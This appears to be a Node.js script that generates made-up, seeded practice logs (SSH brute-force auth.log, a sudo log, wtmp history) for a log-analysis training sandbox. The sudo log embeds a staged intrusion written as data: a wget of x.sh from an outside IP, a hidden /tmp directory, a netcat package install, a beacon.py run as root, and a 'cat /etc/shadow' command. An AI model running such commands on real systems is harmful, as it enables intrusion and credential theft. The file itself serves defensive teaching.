// Generates the made-up practice logs for the sandbox, the same every run:
//
//   sandbox/files/auth.log    SSH log (Mar 15-21): failed, invalid-user and accepted logins
//   sandbox/files/auth2.log   sudo-heavy log (Apr 18-21): USER= PWD= COMMAND= lines
//   sandbox/files/wtmp.txt    login history for `last` (utmpdump text format)
//   public/lab/auth.log       a copy the sandbox can download with wget / curl
//
//   node scripts/gen-lab-data.mjs
import { mkdirSync, writeFileSync } from 'node:fs';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';

const ROOT = join(dirname(fileURLToPath(import.meta.url)), '..');

// Small seeded PRNG (mulberry32), so the logs never change between builds.
function rng(seed) {
  let a = seed >>> 0;
  return () => {
    a = (a + 0x6d2b79f5) >>> 0;
    let t = a;
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}
const rand = rng(20261217);
const int = (lo, hi) => lo + Math.floor(rand() * (hi - lo + 1));
const pick = (arr) => arr[Math.floor(rand() * arr.length)];

const MONTHS = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
const pad = (n, w = 2) => String(n).padStart(w, '0');
/** syslog timestamp: "Mar 15 08:12:41" (day padded with a space, like real syslog). */
function stamp(t) {
  const d = new Date(t * 1000);
  return `${MONTHS[d.getUTCMonth()]} ${String(d.getUTCDate()).padStart(2, ' ')} ${pad(d.getUTCHours())}:${pad(d.getUTCMinutes())}:${pad(d.getUTCSeconds())}`;
}
const at = (month, day, h = 0, m = 0, s = 0) => Date.UTC(2026, month - 1, day, h, m, s) / 1000;

let pid = 2200;
const nextPid = () => (pid += int(1, 9));

// ------------------------------------------------------------------ auth.log
function authLog() {
  const HOST = 'server01';
  const start = at(3, 15, 0, 0, 5);
  const end = at(3, 21, 23, 59, 0);
  const ev = []; // [time, text]
  const add = (t, text) => ev.push([t, `${stamp(t)} ${HOST} ${text}`]);

  // Attackers: IP -> number of "Failed password" attempts against real users.
  // 203.0.113.77 makes exactly 49, for the "find one count" example.
  const attackers = [
    ['175.126.176.21', 812],
    ['61.177.172.13', 604],
    ['218.92.0.112', 377],
    ['45.148.10.62', 251],
    ['103.99.0.122', 166],
    ['141.98.11.23', 93],
    ['203.0.113.77', 49],
    ['198.51.100.14', 31],
    ['185.220.101.9', 22],
    ['92.118.39.80', 12],
  ];
  const realUsers = ['root', 'root', 'root', 'admin', 'profile1', 'ubuntu', 'ubuntu', 'backup'];
  const fakeUsers = ['test', 'oracle', 'guest', 'postgres', 'baduser', 'user', 'ftpuser', 'pi', 'git', 'support', 'mysql', 'deploy'];

  for (const [ip, n] of attackers) {
    let t = start + int(0, 86400 * 5);
    for (let i = 0; i < n; i++) {
      t += int(2, 600);
      if (t > end) t = start + int(0, 86400 * 6);
      const p = nextPid();
      add(t, `sshd[${p}]: Failed password for ${pick(realUsers)} from ${ip} port ${int(30000, 65000)} ssh2`);
      // Some attackers also try names that don't exist on the server.
      if (rand() < 0.35) {
        const u = pick(fakeUsers);
        const p2 = nextPid();
        const port = int(30000, 65000);
        add(t + 1, `sshd[${p2}]: Invalid user ${u} from ${ip} port ${port}`);
        add(t + 3, `sshd[${p2}]: Failed password for invalid user ${u} from ${ip} port ${port} ssh2`);
        add(t + 4, `sshd[${p2}]: Connection closed by invalid user ${u} ${ip} port ${port} [preauth]`);
      }
    }
  }

  // Legitimate logins from the office network.
  const staff = [
    ['profile1', '192.168.86.23'],
    ['ubuntu', '192.168.86.40'],
    ['admin', '10.0.4.15'],
  ];
  for (let day = 15; day <= 21; day++) {
    for (const [u, ip] of staff) {
      const t = at(3, day, int(7, 10), int(0, 59), int(0, 59));
      const p = nextPid();
      const port = int(40000, 60000);
      add(t, `sshd[${p}]: Accepted password for ${u} from ${ip} port ${port} ssh2`);
      add(t, `sshd[${p}]: pam_unix(sshd:session): session opened for user ${u}(uid=${u === 'ubuntu' ? 1000 : 1001}) by (uid=0)`);
      const t2 = t + int(1200, 28000);
      add(t2, `sshd[${p}]: Received disconnect from ${ip} port ${port}:11: disconnected by user`);
      add(t2, `sshd[${p}]: pam_unix(sshd:session): session closed for user ${u}`);
    }
  }
  // The break-in: one accepted login from the main attacker.
  add(at(3, 19, 3, 22, 17), `sshd[31337]: Accepted password for profile1 from 175.126.176.21 port 50812 ssh2`);

  // Hourly cron noise.
  for (let t = at(3, 15, 0, 17, 1); t < end; t += 3600) {
    const p = nextPid();
    add(t, `CRON[${p}]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)`);
    add(t + 1, `CRON[${p}]: pam_unix(cron:session): session closed for user root`);
  }

  ev.sort((a, b) => a[0] - b[0]);
  return ev.map((e) => e[1]).join('\n') + '\n';
}

// ------------------------------------------------------------------ auth2.log
function auth2Log() {
  const HOST = 'webserver01';
  const ev = [];
  const add = (t, text) => ev.push([t, `${stamp(t)} ${HOST} ${text}`]);
  const sudo = (t, user, pwd, cmd) =>
    add(t, `sudo:   ${user} : TTY=pts/${int(0, 2)} ; PWD=${pwd} ; USER=root ; COMMAND=${cmd}`);

  const ubuntuCmds = [
    '/usr/bin/apt-get update',
    '/usr/bin/apt-get install python3',
    '/usr/bin/apt-get install nginx',
    '/usr/bin/systemctl restart nginx',
    '/usr/bin/tail -n 50 /var/log/nginx/error.log',
    '/usr/bin/cat /etc/shadow',
    '/usr/bin/python3 /opt/app/manage.py migrate',
    '/usr/bin/cp app.conf /etc/nginx/sites-available/',
  ];
  const ubuntuDirs = ['/home/ubuntu', '/home/ubuntu', '/home/ubuntu', '/opt/app', '/var/www/html'];
  const rootCmds = ['/usr/bin/python3 backup.py', '/usr/bin/tar -czf /root/www.tgz /var/www', '/usr/bin/systemctl status ssh'];

  for (let day = 18; day <= 21; day++) {
    // A busy admin, mostly as ubuntu.
    for (let i = 0; i < 70; i++) {
      const t = at(4, day, int(8, 18), int(0, 59), int(0, 59));
      sudo(t, 'ubuntu', pick(ubuntuDirs), pick(ubuntuCmds));
      add(t, `sudo: pam_unix(sudo:session): session opened for user root(uid=0) by ubuntu(uid=1000)`);
      add(t + int(1, 20), `sudo: pam_unix(sudo:session): session closed for user root`);
    }
    for (let i = 0; i < 6; i++) {
      const t = at(4, day, int(0, 23), int(0, 59), int(0, 59));
      sudo(t, 'root', '/root', pick(rootCmds));
    }
    // Hourly cron.
    for (let h = 0; h < 24; h++) {
      const p = nextPid();
      add(at(4, day, h, 17, 1), `CRON[${p}]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)`);
      add(at(4, day, h, 17, 2), `CRON[${p}]: pam_unix(cron:session): session closed for user root`);
    }
  }

  // The suspicious part (Apr 20): commands run from /tmp, ending in a python3 run as root.
  const evil = [
    [at(4, 20, 2, 14, 9), 'www-data', '/tmp', '/usr/bin/wget http://45.148.10.62/x.sh'],
    [at(4, 20, 2, 14, 40), 'www-data', '/tmp', '/usr/bin/chmod +x x.sh'],
    [at(4, 20, 2, 15, 2), 'www-data', '/tmp', '/usr/bin/mkdir /tmp/.cache2'],
    [at(4, 20, 2, 15, 30), 'www-data', '/tmp', '/usr/bin/cp x.sh /tmp/.cache2/'],
    [at(4, 20, 2, 16, 11), 'www-data', '/tmp', '/usr/bin/dpkg -i /tmp/nc.deb'],
    [at(4, 20, 2, 17, 45), 'www-data', '/tmp', '/usr/bin/python3 /tmp/.cache2/beacon.py'],
    [at(4, 20, 2, 19, 3), 'www-data', '/tmp', '/usr/bin/rm x.sh'],
  ];
  for (const [t, u, pwd, cmd] of evil) sudo(t, u, pwd, cmd);

  ev.sort((a, b) => a[0] - b[0]);
  return ev.map((e) => e[1]).join('\n') + '\n';
}

// ------------------------------------------------------------------ wtmp
function wtmp() {
  const iso = (t) => new Date(t * 1000).toISOString().replace(/\.\d+Z$/, ',000000+00:00');
  const rows = [];
  const rec = (type, p, id, user, line, host, t) =>
    rows.push(`[${type}] [${pad(p, 5)}] [${id.padEnd(4)}] [${user.padEnd(8)}] [${line.padEnd(12)}] [${host.padEnd(20)}] [${(/^[0-9.]+$/.test(host) ? host : '0.0.0.0').padEnd(15)}] [${iso(t)}]`);
  const boot = at(12, 1, 6, 0, 0);
  rec(2, 0, '~~', 'reboot', '~', '6.6.71-0-virt', boot);
  const sessions = [
    ['student', 'pts/0', '192.168.86.23', at(12, 3, 9, 12, 44), at(12, 3, 11, 2, 9)],
    ['diana', 'pts/1', '192.168.86.40', at(12, 3, 14, 5, 0), at(12, 3, 14, 48, 31)],
    ['student', 'pts/0', '10.0.4.15', at(12, 4, 8, 30, 12), at(12, 4, 9, 1, 2)],
    ['bob', 'pts/2', '192.168.86.51', at(12, 4, 22, 41, 7), at(12, 4, 23, 59, 58)],
    ['student', 'pts/1', '175.126.176.21', at(12, 5, 3, 22, 17), at(12, 5, 3, 40, 0)],
    ['grace', 'pts/0', '192.168.86.23', at(12, 6, 10, 0, 1), at(12, 6, 12, 15, 0)],
    ['tc', 'tty1', '', at(12, 7, 7, 45, 0), at(12, 7, 8, 5, 0)],
  ];
  let p = 1200;
  for (const [u, line, host, t1, t2] of sessions) {
    p += 37;
    const id = line.replace(/^(pts\/|tty)/, 'ts/').slice(0, 4);
    rec(7, p, id, u, line, host, t1);
    rec(8, p, id, '', line, '', t2);
  }
  return rows.join('\n') + '\n';
}

const files = {
  'sandbox/files/auth.log': authLog(),
  'sandbox/files/auth2.log': auth2Log(),
  'sandbox/files/wtmp.txt': wtmp(),
};
files['public/lab/auth.log'] = files['sandbox/files/auth.log'];

for (const [path, text] of Object.entries(files)) {
  const full = join(ROOT, path);
  mkdirSync(dirname(full), { recursive: true });
  writeFileSync(full, text);
  console.log(`${path}: ${text.split('\n').length - 1} lines`);
}
